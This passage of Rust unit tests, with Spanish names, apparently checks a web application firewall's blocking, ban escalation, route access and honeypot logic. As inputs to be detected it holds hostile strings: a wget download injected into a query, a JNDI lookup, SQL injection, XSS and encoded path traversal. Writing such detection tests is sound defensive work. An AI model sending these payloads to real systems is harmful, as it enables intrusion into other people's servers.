        assert!(walk("1.1.1.6", "o").iter().all(|v| *v == Verdict::Pass));
        own(&|o| o.mode = None);
        set_rule(&e, rules::BEHAVIOR, Mode::Off);
        assert!(walk("1.1.1.7", "o").iter().all(|v| *v == Verdict::Pass));
    }

    #[test]
    fn si_la_app_esta_caida_no_bloquea_a_nadie() {
        let e = engine("");
        for i in 0..40 {
            for n in 0..10 {
                answers(&e, &format!("1.1.1.{n}"), 500, "/a", &i.to_string());
            }
        }
        // el primero que junta 30 llega cuando ya les falla a todos
        assert!(e.store().state.blocks.is_empty());
        // que muchos prueben claves no tapa a quien junta otros errores
        let e = engine("");
        for n in 0..10 {
            answers(&e, &format!("2.1.1.{n}"), 401, "/login", "x");
        }
        for i in 0..30 {
            answers(&e, "2.1.1.99", 500, "/a", &i.to_string());
        }
        assert_eq!(e.store().state.blocks[0].rule, "errors-500");
    }

    #[test]
    fn el_cuerpo_se_rechaza_de_fabrica_y_quien_ya_estaba_sigue_igual() {
        let mut e = engine("");
        let app = e.config.apps[0].clone();
        assert_eq!(e.settings(&app).1, Mode::Deny);
        // un servidor que viene de antes: su proyecto solo registraba
        let mut store = Store::open(&e.config.data_dir).unwrap();
        store.state.firm = false;
        store.keep_body(&e.config.apps);
        assert_eq!(store.state.apps["a"].body, Some(Mode::Monitor));
        // una sola vez: lo que escoja después se queda
        store.state.apps.get_mut("a").unwrap().body = None;
        store.keep_body(&e.config.apps);
        assert_eq!(store.state.apps["a"].body, None);
        // y lo que su archivo ya decía manda
        store.state.firm = false;
        e.config.apps[0].body = Some(Mode::Block);
        store.keep_body(&e.config.apps);
        assert_eq!(store.state.apps["a"].body, None);
    }

    #[test]
    fn lo_que_solo_registra_no_tapa_lo_que_bloquea() {
        let e = engine("");
        // `shell-word` solo registra y va antes que `event-handler`
        assert_eq!(go(&e, "1.1.1.1", "/?a=x;ls;"), Verdict::Pass);
        assert_eq!(
            go(&e, "1.1.1.1", "/?a=x;ls;&b=<x onerror=1>"),
            Verdict::Deny
        );
        // y lo que solo rechaza no tapa lo que bloquea
        set_rule(&e, "union-select", Mode::Deny);
        assert_eq!(go(&e, "1.1.1.2", "/?a=1 union select 2"), Verdict::Deny);
        assert!(e.store().state.blocks.is_empty());
        go(&e, "1.1.1.2", "/?a=1 union select 2&b=${jndi:ldap://x}");
        assert_eq!(e.store().state.blocks[0].rule, "jndi");
    }

    #[test]
    fn cada_cosa_bloquea_lo_suyo() {
        let e = engine("");
        let lasts = |ip: &str, uri: &str| {
            go(&e, ip, uri);
            let store = e.store();
            let b = store.state.blocks.last().unwrap();
            assert_eq!(b.net, ip::parse_net(ip).unwrap());
            b.until.map(|u| (u - b.at) / DAY)
        };
        assert_eq!(lasts("1.1.1.1", "/.env"), Some(7));
        assert_eq!(lasts("1.1.1.2", "/?q=1;wget%20http://x.co/a"), None);
        // quien vuelve a caer sube un escalón
        let net = ip::parse_net("1.1.1.1").unwrap();
        e.store().unblock(&net, "a");
        assert_eq!(lasts("1.1.1.1", "/.env"), Some(30));
        // en un cuerpo cabe código pegado en un chat
        assert_eq!(rules::severity("x", "rce", true), Severity::Low);
    }

    #[test]
    fn cada_proyecto_escoge_cuanto_dura_un_bloqueo() {
        let e = engine("");
        let set = |bans: Bans| {
            let mut store = e.store();
            store.state.apps.entry("a".into()).or_default().bans = bans;
        };
        let lasts = |ip: &str, uri: &str| {
            go(&e, ip, uri);
            let mut store = e.store();
            let b = store.state.blocks.last().unwrap().clone();
            assert_eq!(b.net, ip::parse_net(ip).unwrap());
            store.unblock(&b.net, "a");
            b.until.map(|u| (u - b.at) / HOUR)
        };
        set(Bans {
            medium: 2 * 60,
            high: Bans::FOREVER,
            critical: 5 * 60,
            ..Bans::default()
        });
        assert_eq!(lasts("1.1.1.1", "/.env"), Some(2));
        // repetir no lo vuelve definitivo, aunque el nivel de arriba lo sea
        assert_eq!(lasts("1.1.1.1", "/.env"), Some(2));
        assert_eq!(lasts("1.1.1.2", "/?q=1;wget%20http://x.co/a"), Some(5));
        assert_eq!(lasts("1.1.1.3", "/?a=1&b=${jndi:ldap://x}"), Some(5));
        // ni lo acorta, si el de arriba dura menos
        let odd = Bans {
            low: 50,
            medium: 20,
            high: 30,
            critical: 40,
        };
        let minutes = |s, again| odd.repeated(s, again).map(|ms| ms / MINUTE);
        assert_eq!(minutes(Severity::Low, 9), Some(50));
        assert_eq!(minutes(Severity::Medium, 1), Some(30));
        assert_eq!(minutes(Severity::Critical, 9), Some(40));
    }

    #[test]
    fn atacar_bloqueado_suma() {
        let e = engine("[[apps]]\nid='b'\nname='B'\nhosts=['c.co']");
        let net = ip::parse_net("1.1.1.1").unwrap();
        let left = || {
            let mut store = e.store();
            let block = store.block_of(&net, "a").unwrap();
            block.until.map(|u| (u - block.at + MINUTE) / HOUR)
        };
        let hours = |days: u64| Some(days * 24);
        go(&e, "1.1.1.1", "/.env");
        assert_eq!(left(), hours(7));
        // seguir llamando no suma
        for _ in 0..50 {
            go(&e, "1.1.1.1", "/carrito?id=3");
        }
        assert_eq!(left(), hours(7));
        // otro ataque sí, y el mismo una sola vez por hora
        for _ in 0..50 {
            go(
                &e,
                "1.1.1.1",
                "/x?id=1%27%20UNION%20SELECT%20a,b%20FROM%20users--",
            );
        }
        assert_eq!(left(), hours(37));
        assert_eq!(go(&e, "1.1.1.2", "/carrito"), Verdict::Pass);
        // uno definitivo lo deja para siempre, y ahí se queda
        go(&e, "1.1.1.1", "/?q=1;wget%20http://x.co/a");
        assert_eq!(left(), None);
        go(&e, "1.1.1.1", "/.git/config");
        assert_eq!(left(), None);
        assert_eq!(e.store().state.blocks.len(), 1);
        assert!(e.store().unblock(&net, "a"));
        assert_eq!(go(&e, "1.1.1.1", "/carrito"), Verdict::Pass);
    }

    #[test]
    fn sumar_respeta_lo_que_alguien_decidio() {
        let e = engine("[[apps]]\nid='b'\nname='B'\nhosts=['c.co']");
        let by_hand = |net: &str, scope: Option<&str>, until| {
            e.store().block(Block {
                net: ip::parse_net(net).unwrap(),
                rule: rules::MANUAL.into(),
                kind: rules::MANUAL.into(),
                app: "a".into(),
                scope: scope.map(Into::into),
                detail: "Lo dijo Ana".into(),
                at: now(),
                until,
                hits: 0,
                account: None,
            });
        };
        let of = |ip: &str, app: &str| {
            let net = ip::parse_net(ip).unwrap();
            e.store().block_of(&net, app).cloned()
        };
        // solo en un proyecto: el ataque ya vale en todos, y el motivo sigue siendo el de ella
        by_hand("1.1.1.1", Some("a"), Some(now() + HOUR));
        go(&e, "1.1.1.1", "/carrito");
        assert!(of("1.1.1.1", "b").is_none());
        go(&e, "1.1.1.1", "/.env");
        let block = of("1.1.1.1", "b").unwrap();
        assert_eq!(block.detail, "Lo dijo Ana");
        assert!(block.until.unwrap() > now() + 7 * DAY);
        // de un rango solo cae más la que atacó
        by_hand("2.2.2.0/24", None, Some(now() + HOUR));
        go(&e, "2.2.2.2", "/.env");
        assert!(of("2.2.2.2", "a").unwrap().until.unwrap() > now() + 7 * DAY);
        assert!(of("2.2.2.3", "a").unwrap().until.unwrap() <= now() + HOUR);
        // nunca más de un año, ni menos de lo que ya tenía
        let far = now() + 500 * DAY;
        by_hand("3.3.3.3", None, Some(far));
        go(&e, "3.3.3.3", "/.env");
        assert_eq!(of("3.3.3.3", "a").unwrap().until, Some(far));
    }

    #[test]
    fn la_cuenta_bloqueada_que_ataca_suma_aparte() {
        let e = engine("upstream=5000\nidentity={path='/quien'}\nblock_reach='customer'");
        let app = &e.config.apps[0];
        let session = |attacks| customer("tienda", Cap::General, attacks);
        let visit = |ip: &str, uri: &str, attacks, body: Option<&str>| {
            let r = Request {
                app,
                ip: ip.parse().unwrap(),
                method: "GET",
                uri,
                agent: "Mozilla",
                headers: None,
                session: session(attacks),
            };
            let (verdict, seen) = e.check(&r);
            if let Some(body) = body {
                e.insisted_body(&r, &seen, body, false);
            }
            e.done(&r, seen, Some(200), None, None);
            verdict
        };
        let Session::Valid(account) = session(Cap::General) else {
            unreachable!()
        };
        let until = || e.store().account_block("a", &account.who).map(|b| b.until);
        let days = || until().unwrap().map(|u| (u - now() + HOUR) / DAY);
        visit("1.1.1.1", "/.env", Cap::General, None);
        assert_eq!(days(), Some(7));
        // desde otra IP: navegar no suma, atacar sí
        assert_eq!(visit("2.2.2.2", "/", Cap::General, None), Verdict::Deny);
        assert_eq!(days(), Some(7));
        visit("2.2.2.2", "/.env", Cap::General, None);
        assert_eq!(days(), Some(14));
        // la misma regla desde otra IP es lo mismo
        visit("2.2.2.3", "/.env", Cap::General, None);
        assert_eq!(days(), Some(14));
        // lo suyo no se acaba con el bloqueo de la IP
        for block in &mut e.store().state.blocks {
            block.until = Some(1);
        }
        e.store().sweep();
        assert_eq!(days(), Some(14));
        // en el cuerpo hay que insistir, igual que sin bloqueo
        let attack = "{\"q\":\"1' UNION SELECT a,b FROM users--\"}";
        visit("2.2.2.4", "/", Cap::General, Some(attack));
        assert_eq!(days(), Some(14));
        // y uno definitivo la deja por fuera para siempre, hasta que alguien deje entrar su IP
        visit("2.2.2.2", "/?q=1;wget%20http://x.co/a", Cap::General, None);
        assert_eq!(until(), Some(None));
        let net = ip::parse_net("1.1.1.1").unwrap();
        e.store().unblock(&net, "a");
        assert_eq!(until(), None);
    }

    #[test]
    fn la_ip_bloqueada_deja_por_fuera_sus_cuentas() {
        let e = engine(
            "upstream=1\n[apps.identity]\npath='/who'\n[[apps]]\nid='b'\nname='B'\nhosts=['c.co']",
        );
        let who = |user: Option<&str>, customer: &str| Who {
            user_id: user.map(Into::into),
            customer_id: Some(customer.into()),
            ..Who::default()
        };
        let (ana, tienda, lejos, amiga) = (
            who(Some("ana"), "c1"),
            who(None, "c2"),
            who(Some("luis"), "c1"),
            who(Some("eva"), "c3"),
        );
        for (who, ip) in [
            (&ana, "1.1.1.1"),
            (&tienda, "1.1.1.1"),
            (&lejos, "2.2.2.2"),
            (&amiga, "1.1.1.1"),
        ] {
            let visit = crate::accounts::Visit {
                who,
                ip,
                route: None,
                device: "",
                stopped: false,
                failed: false,
            };
            e.stats().accounts.visit("a", &visit);
        }
        e.store().trust_account(store::AccountTrust {
            app: "a".into(),
            by: crate::accounts::By::User,
            id: "eva".into(),
            name: None,
            note: String::new(),
            at: 0,
        });
        let out = |who: &Who| e.store().account_block("a", who).is_some();
        go(&e, "1.1.1.1", "/.env");
        assert!(out(&ana) && out(&tienda));
        // ni quien usa otra IP, aunque sea del mismo cliente, ni la de confianza
        assert!(!out(&lejos) && !out(&amiga));
        let net = ip::parse_net("1.1.1.1").unwrap();
        e.store().unblock(&net, "a");
        assert!(!out(&ana) && !out(&tienda));
        // la que se bloqueó a mano sigue por fuera al quitar la IP
        e.store().block_account(AccountBlock {
            app: "a".into(),
            by: crate::accounts::By::User,
            id: "ana".into(),
            name: None,
            note: String::new(),
            at: 0,
            until: None,
            ips: false,
            hits: 0,
            nets: vec![],
            own: false,
        });
        go(&e, "1.1.1.1", "/.env");
        assert!(out(&tienda));
        e.store().unblock(&net, "a");
        assert!(out(&ana) && !out(&tienda));
    }

    #[test]
    fn lo_que_solo_rechazaba_sigue_igual_al_actualizar() {
        let e = engine("");
        route(&e, "* /sql/*", skip(&["sqli", "operator"]));
        route(&e, "* /otra/*", skip(&["sqli"]));
        e.store().state.tools = false;
        for id in ["vpn", "country", "tor", "account-tokens", "flood"] {
            set_rule(&e, id, Mode::Block);
        }
        e.store().state.split = false;
        e.store().touch();
        let unsaved = e.store().take_unsaved();
        unsaved.save().unwrap();
        let again = Store::open(&e.config.data_dir).unwrap();
        let modes = &again.state.apps["a"].rules;
        for (id, mode) in [
            ("vpn", Mode::Deny),
            ("country", Mode::Deny),
            ("tor", Mode::Block),
            ("account-tokens", Mode::Block),
            ("flood", Mode::Block),
        ] {
            assert_eq!(modes[id], mode, "{id}");
        }
        let skips = |route: &str| again.state.apps["a"].routes[route].skip.join(" ");
        assert_eq!(
            skips("* /sql/*"),
            "sqli operator mongo graphql redis elastic"
        );
        assert_eq!(skips("* /otra/*"), "sqli");
    }

    #[test]
    fn una_ruta_hereda_de_su_grupo() {
        let e = engine("");
        route(&e, "* /v1/sql/*", skip(&["xss"]));
        let limit = RouteSettings {
            limit: Some(2),
            ..Default::default()
        };
        route(&e, "GET /v1/sql/query", limit);
        for _ in 0..2 {
            assert_eq!(
                go(&e, "1.1.1.1", "/v1/sql/query?a=%3Cscript%3E"),
                Verdict::Pass
            );
        }
        assert_eq!(go(&e, "1.1.1.1", "/v1/sql/query"), Verdict::Wait);
    }

    #[test]
    fn el_cuerpo_solo_se_anota_si_no_se_pide_mas() {
        let r = |e: &Engine| {
            let app = &e.config.apps[0];
            let r = Request {
                app,
                ip: "1.1.1.1".parse().unwrap(),
                method: "POST",
                uri: "/q",
                agent: "x",
                headers: None,
                session: Session::None,
            };
            e.check_body(&r, r#"{"sql":"select 1 union select 2"}"#, false)
                .map_or(Verdict::Pass, |x| x.0)
        };
        let e = engine("body='monitor'");
        assert_eq!(r(&e), Verdict::Pass);
        assert_eq!(e.store().events.len(), 1);
        // de fábrica no pasa, y la IP sigue entrando
        let e = engine("");
        assert_eq!(r(&e), Verdict::Deny);
        assert!(e.store().state.blocks.is_empty());
        assert_eq!(r(&engine("body='block'")), Verdict::Deny);
    }

    #[test]
    fn una_ruta_que_corre_sql() {
        let e = engine("body='block'");
        route(&e, "* /v1/query/*", skip(&["sqli"]));
        let send = |uri, body: &str| {
            let r = Request {
                app: &e.config.apps[0],
                ip: "1.1.1.1".parse().unwrap(),
                method: "POST",
                uri,
                agent: "x",
                headers: None,
                session: Session::None,
            };
            e.check_body(&r, body, false).map_or(Verdict::Pass, |x| x.0)
        };
        let sql = r#"{"sql":"select 1 union select 2"}"#;
        assert_eq!(send("/v1/query", sql), Verdict::Pass);
        assert!(e.store().events.is_empty());
        // solo se salta el SQL, y solo ahí
        assert_eq!(send("/v1/query", r#"{"a":{"__proto__":1}}"#), Verdict::Deny);
        assert_eq!(send("/v1/otra", sql), Verdict::Deny);
        assert_eq!(go(&e, "2.2.2.2", "/v1/query/.env"), Verdict::Deny);
    }

    fn route(e: &Engine, pattern: &str, settings: RouteSettings) {
        let mut store = e.store();
        let own = store.state.apps.entry("a".into()).or_default();
        own.routes.insert(pattern.into(), settings);
    }

    #[test]
    fn limite_y_acceso_por_ruta() {
        let e = engine("");
        // cuenta por minuto: que no cambie a la mitad
        while now() % MINUTE > MINUTE - 2_000 {
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        let limit = RouteSettings {
            limit: Some(2),
            ..Default::default()
        };
        route(&e, "GET /v1/auth/*", limit);
        for uri in ["/v1/auth/a", "/V1/Auth/b/"] {
            assert_eq!(go(&e, "1.1.1.1", uri), Verdict::Pass);
        }
        assert_eq!(go(&e, "1.1.1.1", "/v1/%61uth/c"), Verdict::Wait);
        assert_eq!(go(&e, "1.1.1.1", "/v1/authors"), Verdict::Pass);
        assert_eq!(go(&e, "2.2.2.2", "/v1/auth/a"), Verdict::Pass);

        let access = |access| RouteSettings {
            access,
            ..Default::default()
        };
        route(&e, "* /interno", access(Access::Trusted));
        let off = RouteSettings {
            off: true,
            ..Default::default()
        };
        route(&e, "* /viejo", off);
        assert_eq!(go(&e, "1.1.1.1", "/interno"), Verdict::Deny);
        assert_eq!(go(&e, "9.9.9.9", "/interno"), Verdict::Pass);
        assert_eq!(go(&e, "9.9.9.9", "/viejo"), Verdict::Off);
        assert!(e.store().state.blocks.is_empty());
    }

    #[test]
    fn tramos_de_una_ruta() {
        assert_eq!(slot("{Token}"), Some(0));
        assert_eq!(slot("{token:24+}"), Some(24));
        for bad in ["{}", "{a:}", "{a:0+}", "{a:9}", "{a", "a{b}", "{a:.*}", "x"] {
            assert_eq!(slot(bad), None, "{bad}");
        }
        let e = engine("");
        let access = |access| RouteSettings {
            access,
            ..Default::default()
        };
        route(&e, "* /*", access(Access::Trusted));
        for path in ["GET /{token:24+}", "GET /resume/{Token}", "* /a/{x}/foto/*"] {
            route(&e, path, access(Access::Open));
        }
        route(&e, "* /resume/lista", access(Access::Trusted));
        let (token, letters) = (
            "NmIyZWU4OGYwYzQ4MDkuOTQ0MDY2NTQ",
            "NmIyZWUxNGFmZTlhYWIuYWJjZGVmZ2h",
        );
        for uri in [
            format!("/{token}"),
            format!("/{token}/?a=1"),
            format!("/{letters}"),
            format!("/resume/{token}"),
            "/resume/12".into(),
            "/a/12/foto/x/y".into(),
            "/a/b/foto".into(),
        ] {
            assert_eq!(go(&e, "1.1.1.1", &uri), Verdict::Pass, "{uri}");
        }
        for uri in [
            "/".to_string(),
            "/admin".into(),
            "/login".into(),
            "/123456".into(),
            format!("/{token}/admin"),
            format!("/admin/{token}"),
            format!("/{token}.php"),
            format!("/admin%2f{token}"),
            format!("/resume/{token}/x"),
            format!("/resume/../{token}"),
            "/resume".into(),
            "/resume/lista".into(),
            "/resume/%2e%2e".into(),
            "/a/b/otra".into(),
        ] {
            assert_eq!(go(&e, "1.1.1.1", &uri), Verdict::Deny, "{uri}");
        }
    }

    #[test]
    fn abierta_dentro_de_lo_cerrado() {
        let e = engine("");
        let access = |access| RouteSettings {
            access,
            ..Default::default()
        };
        route(&e, "* /*", access(Access::Trusted));
        for path in ["* /", "* /login", "* /web/*", "GET /muy/larga/*"] {
            route(&e, path, access(Access::Open));
        }
        route(&e, "* /web/admin/*", access(Access::Trusted));
        // más corta que la de arriba, pero con método: manda la dirección más larga
        route(&e, "* /muy/larga/x/*", access(Access::Trusted));
        for uri in [
            "/",
            "/?a=1",
            "/login",
            "/Login/",
            "/web/a/b.css",
            "/web",
            "/muy/larga/a",
        ] {
            assert_eq!(go(&e, "1.1.1.1", uri), Verdict::Pass, "{uri}");
        }
        for uri in [
            "/admin",
            "/login/x",
            "/loginx",
            "/webs",
            "/web/admin/x",
            "/muy/larga/x/y",
            "/web/../admin",
            "/web/%2e%2e/admin",
            "/web/%252e%252e/admin",
            "/web/%25252e%25252e/admin",
            "/web/..;/admin",
            "/web/..%2fadmin",
            "/web/..%5cadmin",
            "/web//admin",
            "/web/./admin/x",
        ] {
            assert_eq!(go(&e, "1.1.1.1", uri), Verdict::Deny, "{uri}");
        }
        // los de confianza siguen entrando a todo, y no se bloqueó a nadie por esto
        assert_eq!(go(&e, "9.9.9.9", "/admin"), Verdict::Pass);
    }

    #[test]
    fn grupos() {
        let e = engine("");
        let group = |id: &str, net: &str, scope: Option<&str>, full| crate::store::Group {
            id: id.into(),
            name: id.into(),
            scope: scope.map(Into::into),
            full,
            members: vec![crate::store::Member {
                net: ip::parse_net(net).unwrap(),
                note: String::new(),
            }],
        };
        e.store().state.groups = vec![
            group("oficina", "4.4.0.0/16", Some("a"), false),
            group("otro", "5.5.5.5", Some("b"), false),
            group("total", "7.7.7.7", None, true),
        ];
        let only = RouteSettings {
            access: Access::Trusted,
            groups: vec!["oficina".into(), "otro".into()],
            ..Default::default()
        };
        route(&e, "* /admin/*", only);
        assert_eq!(go(&e, "4.4.1.1", "/admin/x"), Verdict::Pass);
        assert_eq!(go(&e, "1.1.1.1", "/admin/x"), Verdict::Deny);
        // de otro proyecto no cuenta; el de confianza total entra y no se revisa
        assert_eq!(go(&e, "5.5.5.5", "/admin/x"), Verdict::Deny);
        assert_eq!(go(&e, "7.7.7.7", "/admin/x"), Verdict::Pass);
        assert_eq!(go(&e, "7.7.7.7", "/.env"), Verdict::Pass);
        // el de la oficina entra, pero se sigue revisando
        assert_eq!(go(&e, "4.4.1.1", "/admin/x?a=%3Cscript%3E"), Verdict::Deny);
        e.store().remove_group("oficina");
        assert_eq!(go(&e, "4.4.1.2", "/admin/x"), Verdict::Deny);
    }

    #[test]
    fn cuanto_suma_cada_regla() {
        let e = engine("");
        let code = "let n = 0; for (let i = 0; i < 2000; i++) n += i; return n < 0";
        let custom = store::Custom {
            id: "lenta".into(),
            name: "lenta".into(),
            code: code.into(),
            conditions: Value::Null,
            mode: Mode::Block,
            trusted: false,
            at: 0,
        };
        e.scripts.set("a", &[custom]);
        set_rule(&e, "union-select", Mode::Off);
        for i in 0..400 {
            let ip = format!("1.1.{}.{}", i / 200, i % 200);
            assert_eq!(go(&e, &ip, "/v1/users?name=ana&page=2"), Verdict::Pass);
        }
        let said = e.costs.of("a");
        let ns = |id: &str| said["ns"][id].as_f64();
        assert!((10..150).contains(&said["requests"].as_u64().unwrap()));
        for id in ["flood", "bot", "origin", "behavior", "common", "time-based"] {
            assert!(ns(id).is_some(), "{id}: {said}");
        }
        assert!(ns("custom:lenta") > ns("bot"), "{said}");
        assert!(ns("union-select").is_none(), "{said}");
    }

    #[test]
    fn reglas_propias() {
        let e = engine("");
        let custom = |name: &str, code: &str, mode| store::Custom {
            id: name.into(),
            name: name.into(),
            code: code.into(),
            conditions: Value::Null,
            mode,
            trusted: false,
            at: 0,
        };
        let put = |list: Vec<store::Custom>| e.scripts.set("a", &list);
        put(vec![
            custom("anota", "return log('visto')", Mode::Block),
            custom("cierra", "return request.path === '/cerrado'", Mode::Block),
            custom("echa", "if (request.query.x) return ban('x')", Mode::Block),
            custom("rota", "return nada.nada", Mode::Block),
        ]);
        assert_eq!(go(&e, "1.1.1.1", "/"), Verdict::Pass);
        assert_eq!(go(&e, "1.1.1.1", "/cerrado"), Verdict::Deny);
        assert_eq!(go(&e, "1.1.1.1", "/"), Verdict::Pass);
        assert_eq!(e.scripts.failure("rota").unwrap().count, 2);
        // las del sistema siguen
        assert_eq!(go(&e, "1.1.1.9", "/.env"), Verdict::Deny);
        assert_eq!(go(&e, "1.1.1.2", "/?x=1"), Verdict::Deny);
        assert_eq!(go(&e, "1.1.1.2", "/"), Verdict::Deny);
        // la IP de confianza no pasa por ellas
        assert_eq!(go(&e, "9.9.9.9", "/cerrado"), Verdict::Pass);

        // la que mira el cuerpo espera a que llegue si el WAF es el proxy
        let mut e = engine("");
        e.config.apps[0].upstream = Some("127.0.0.1:1".into());
        e.scripts.set(
            "a",
            &[custom(
                "cuerpo",
                "return request.data?.monto > 9",
                Mode::Block,
            )],
        );
        let r = Request {
            app: &e.config.apps[0],
            ip: "1.1.1.1".parse().unwrap(),
            method: "POST",
            uri: "/",
            agent: "x",
            headers: None,
            session: Session::None,
        };
        assert_eq!(e.check(&r).0, Verdict::Pass);
        assert_eq!(
            e.check_custom(&r, Some(b"{\"monto\":10}")).unwrap().0,
            Verdict::Deny
        );
        assert!(e.check_custom(&r, Some(b"{\"monto\":1}")).is_none());
        assert!(e.check_custom(&r, None).is_none());

        // a los de confianza solo los detiene la que también es para ellos, y nunca los bloquea
        let close = |trusted| store::Custom {
            trusted,
            ..custom("pausa", "return ban('pausa')", Mode::Block)
        };
        let friend = Request {
            ip: "9.9.9.9".parse().unwrap(),
            session: Session::None,
            ..r
        };
        e.scripts.set("a", &[close(false)]);
        assert!(e.check_custom(&friend, None).is_none());
        e.scripts.set("a", &[close(true)]);
        assert_eq!(e.check(&friend).0, Verdict::Pass);
        assert_eq!(e.check_custom(&friend, None).unwrap().0, Verdict::Deny);
        assert!(e.store().state.blocks.is_empty());
    }

    #[test]
    fn reglas_por_ruta() {
        let e = engine("");
        route(&e, "GET /html", skip(&["xss"]));
        assert_eq!(go(&e, "1.1.1.1", "/html?a=%3Cscript%3E"), Verdict::Pass);
        assert_eq!(go(&e, "1.1.1.1", "/x?a=%3Cscript%3E"), Verdict::Deny);
        let monitor = RouteSettings {
            mode: Some(Mode::Monitor),
            ..Default::default()
        };
        route(&e, "GET /x", monitor);
        assert_eq!(go(&e, "1.1.1.1", "/x?a=%3Cscript%3E"), Verdict::Pass);
    }

    #[test]
    fn bloqueos_y_confianza_de_un_proyecto() {
        let e = engine("");
        let net = ip::parse_net("4.4.4.4").unwrap();
        let block = |scope: &str| Block {
            net,
            rule: "manual".into(),
            kind: "manual".into(),
            app: String::new(),
            scope: Some(scope.into()),
            detail: String::new(),
            at: now(),
            until: None,
            hits: 0,
            account: None,
        };
        e.store().block(block("otro"));
        assert_eq!(go(&e, "4.4.4.4", "/"), Verdict::Pass);
        e.store().block(block("a"));
        assert_eq!(go(&e, "4.4.4.4", "/"), Verdict::Deny);
        assert!(e.store().unblock(&net, "a"));
        assert_eq!(go(&e, "4.4.4.4", "/"), Verdict::Pass);
        assert_eq!(e.store().state.blocks.len(), 1);
        e.store()
            .trust(net, Some("otro".into()), String::new(), None);
        assert_eq!(go(&e, "4.4.4.4", "/.env"), Verdict::Deny);
    }

    #[test]
    fn nginx_repite_y_se_cuenta_una_vez() {
        let e = engine("");
        let r = Request {
            app: &e.config.apps[0],
            ip: "1.1.1.1".parse().unwrap(),
            method: "GET",
            uri: "/precios",
            agent: "x",
            headers: None,
            session: Session::None,
        };
        for id in ["uno", "uno", "dos"] {
            assert_eq!(e.consult(&r, id), Verdict::Pass);
        }
        assert_eq!(e.stats().live("a", 0, 10, &Default::default()).len(), 2);
    }

    #[test]
    fn rangos_y_reinicio() {
        let e = engine("");
        let net = ip::parse_net("5.5.0.0/16").unwrap();
        e.store().block(Block {
            net,
            rule: "manual".into(),
            kind: "manual".into(),
            app: String::new(),
            scope: None,
            detail: "x".into(),
            at: now(),
            until: None,
            hits: 0,
            account: None,
        });
        assert_eq!(go(&e, "5.5.1.2", "/"), Verdict::Deny);
        go(&e, "1.1.1.1", "/.env");
        let unsaved = e.store().take_unsaved();
        unsaved.save().unwrap();
        let again = Store::open(&e.config.data_dir).unwrap();
        assert_eq!((again.state.blocks.len(), again.events.len()), (2, 1));
    }

    #[test]
    fn carpeta_y_privado() {
        let e = engine("[[apps]]\nid='p'\nname='P'\nhosts=['a.co/priv']\nprivate=true");
        let id = |uri| e.config.app_of("a.co", uri).unwrap().id.as_str();
        for uri in ["/priv", "/priv/x?y", "//%70riv/", "/z/../priv/"] {
            assert_eq!(id(uri), "p");
        }
        for uri in ["/", "/private", "/x/priv", "/priv/.."] {
            assert_eq!(id(uri), "a");
        }
        let r = |uri| Request {
            app: &e.config.apps[1],
            ip: "1.1.1.1".parse().unwrap(),
            method: "GET",
            uri,
            agent: "Mozilla",
            headers: None,
            session: Session::None,
        };
        assert_eq!(e.consult(&r("/priv/buscar?q=algo"), "1"), Verdict::Pass);
        assert_eq!(e.consult(&r("/priv/?q=%3Cscript%3E"), "2"), Verdict::Deny);
        let live = serde_json::to_string(&e.stats().live("p", 0, 9, &Default::default())).unwrap();
        let events = serde_json::to_string(&e.store().events).unwrap();
        for text in [&live, &events] {
            assert!(
                !text.contains("1.1.1.1") && !text.contains("Mozilla"),
                "{text}"
            );
        }
        assert!(!live.contains("algo"));
        // el siguiente sí bloquea: su IP queda para poder quitarla
        assert_eq!(e.consult(&r("/priv/.env"), "3"), Verdict::Deny);
        assert_eq!(e.consult(&r("/priv/"), "4"), Verdict::Deny);
        assert_eq!(e.store().state.blocks.len(), 1);
    }

    #[test]
    fn dominios() {
        let e = engine("");
        assert!(e.config.app_of("A.co:443", "/").is_some());
        assert!(e.config.app_of("x.b.co", "/").is_some());
        assert!(e.config.app_of("b.co", "/").is_none());
    }

    const LURED: &str = "upstream='127.0.0.1:1'\n[[apps]]\nid='b'\nname='B'\nhosts=['b.com']\nupstream='127.0.0.1:1'";
    fn pot(e: &Engine, app: &str, baits: &[&str]) {
        let mut store = e.store();
        let own = store.state.apps.entry(app.into()).or_default();
        own.rules.insert(rules::HONEYPOT.into(), Mode::Block);
        own.honeypot = baits.iter().map(|b| b.to_string()).collect();
    }
    fn ask<'a>(e: &'a Engine, app: usize, ip: &str, uri: &'a str) -> Request<'a> {
        Request {
            app: &e.config.apps[app],
            ip: ip.parse().unwrap(),
            method: "GET",
            uri,
            agent: "Mozilla",
            headers: None,
            session: Session::None,
        }
    }

    #[test]
    fn toda_ip_bloqueada_cae_en_el_honeypot() {
        let e = engine(LURED);
        for (n, kind) in [
            "flood",
            "country",
            "manual",
            "sqli",
            "identity",
            "reputation",
        ]
        .iter()
        .enumerate()
        {
            let ip = format!("8.8.3.{n}");
            e.store().block(Block {
                net: ip::parse_net(&ip).unwrap(),
                rule: (*kind).into(),
                kind: (*kind).into(),
                app: "a".into(),
                scope: None,
                detail: String::new(),
                at: now(),
                until: None,
                hits: 0,
                account: None,
            });
            let lure = |uri: &str| {
                let r = ask(&e, 0, &ip, uri);
                let (verdict, seen) = e.check(&r);
                assert_ne!(verdict, Verdict::Pass, "{kind}");
                e.lure(&r, &seen, None)
            };
            pot(&e, "a", &[]);
            // quien no ataca es alguien detrás de esa IP, salvo que la bloquearan por atacar o por su fama
            let bad = ["sqli", "reputation"].contains(kind);
            assert_eq!(lure("/carrito").unwrap().person, !bad, "{kind}");
            let bite = lure("/.env").unwrap();
            assert!(!bite.person && bite.kind == "probe" && bite.why == *kind);
            // apagado, el rechazo de siempre
            e.store().state.apps.clear();
            assert!(lure("/.env").is_none());
        }
    }

    #[test]
    fn cada_proyecto_escoge_a_quien_contesta() {
        let e = engine(LURED);
        pot(&e, "a", &["/viejo/*"]);
        let set = |id: &str, to| {
            let mut store = e.store();
            let own = store.state.apps.get_mut("a").unwrap();
            own.lured.insert(id.into(), to);
        };
        let ban = |ip: &str, kind: &str| {
            e.store().block(Block {
                net: ip::parse_net(ip).unwrap(),
                rule: kind.into(),
                kind: kind.into(),
                app: "a".into(),
                scope: None,
                detail: String::new(),
                at: now(),
                until: None,
                hits: 0,
                account: None,
            });
        };
        let lure = |ip: &str, uri: &str| {
            let r = ask(&e, 0, ip, uri);
            let seen = e.check(&r).1;
            e.lure(&r, &seen, None)
        };
        ban("8.8.5.1", "manual");
        ban("8.8.5.2", "reputation");
        assert!(lure("8.8.5.1", "/.env").is_some());
        assert!(lure("8.8.5.1", "/carrito").is_some());
        set("manual", store::Lured::None);
        assert!(lure("8.8.5.1", "/carrito").is_none());
